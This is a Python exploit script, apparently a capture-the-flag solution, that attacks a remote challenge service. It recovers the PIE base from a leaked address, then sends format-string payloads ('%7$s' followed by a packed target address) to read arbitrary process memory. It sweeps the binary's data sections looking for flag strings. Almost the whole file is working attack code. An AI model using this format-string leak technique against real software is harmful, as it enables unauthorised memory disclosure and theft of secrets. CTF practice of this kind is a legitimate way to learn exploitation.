#!/usr/bin/env python3
import socket
import re
import struct
import time
import string

HOST = "challs.scriptsorcerers.xyz"
PORT = 10050

MARK = b"END!"

def p64(x):
    return struct.pack("<Q", x)

def recv_until(sock, token=b"Enter input: ", timeout=3):
    sock.settimeout(timeout)
    data = b""
    try:
        while token not in data:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
    except Exception:
        pass
    return data

def leak_offset(off, timeout=3):
    """
    Leak C-string at PIE_base + off.
    Recomputes PIE base from gift each connection because ASLR changes.
    """
    s = socket.create_connection((HOST, PORT), timeout=5)
    banner = recv_until(s, timeout=timeout)

    m = re.search(rb"stdin\): (0x[0-9a-fA-F]+)", banner)
    if not m:
        s.close()
        return None, None, None

    gift = int(m.group(1), 16)
    base = gift - 0x4030
    addr = base + off

    # If p64 contains newline, fgets may truncate it. Skip this rare case.
    if b"\n" in p64(addr):
        s.close()
        return base, addr, None

    # len("%7$sEND!") == 8, so following p64(addr) becomes arg7.
    payload = b"%7$s" + MARK + p64(addr)
    s.sendall(payload + b"\n")
    time.sleep(0.08)

    out = recv_until(s, timeout=timeout)
    s.close()

    out = out.replace(b"Enter input: ", b"")

    if MARK not in out:
        return base, addr, None

    leak = out.split(MARK, 1)[0]
    return base, addr, leak

def nice(bs):
    return "".join(chr(b) if 32 <= b <= 126 else f"\\x{b:02x}" for b in bs)

def printable_score(bs):
    if not bs:
        return 0.0
    good = sum((32 <= b <= 126) or b in b"\r\n\t" for b in bs)
    return good / len(bs)

def scan_range(start, end, name):
    print(f"\n[+] scanning {name}: PIE+{start:#x}..PIE+{end:#x}")
    off = start
    seen = set()

    while off < end:
        try:
            base, addr, leak = leak_offset(off)
        except Exception as e:
            print(f"[!] {name} off={off:#x} error: {e}")
            time.sleep(1)
            off += 1
            continue

        if leak is None:
            off += 1
            continue

        # Avoid printing tons of 1-byte garbage.
        if len(leak) >= 4 and printable_score(leak[:80]) > 0.75:
            text = nice(leak[:200])
            key = (off, text)
            if key not in seen:
                seen.add(key)
                print(f"PIE+{off:04x} @ {addr:#x}: {text!r}")

                low = text.lower()
                if any(x in low for x in ["script", "ctf", "flag", "{", "}", "txt"]):
                    print("    <== INTERESTING")

        # If it looked like a real C-string, jump past it.
        if len(leak) >= 4:
            off += len(leak) + 1
        else:
            off += 1

        time.sleep(0.02)

if __name__ == "__main__":
    # Typical ELF layout:
    # 0x2000..0x3000: .rodata
    # 0x3000..0x5000: GOT/.data/.bss
    #
    # Gift is PIE+0x4030, so flag/global buffers are likely near 0x4040+.
    ranges = [
        (0x2000, 0x3000, ".rodata"),
        (0x3000, 0x3800, ".dynamic-ish"),
        (0x4000, 0x5000, ".data/.bss"),
    ]

    for a, b, name in ranges:
        scan_range(a, b, name)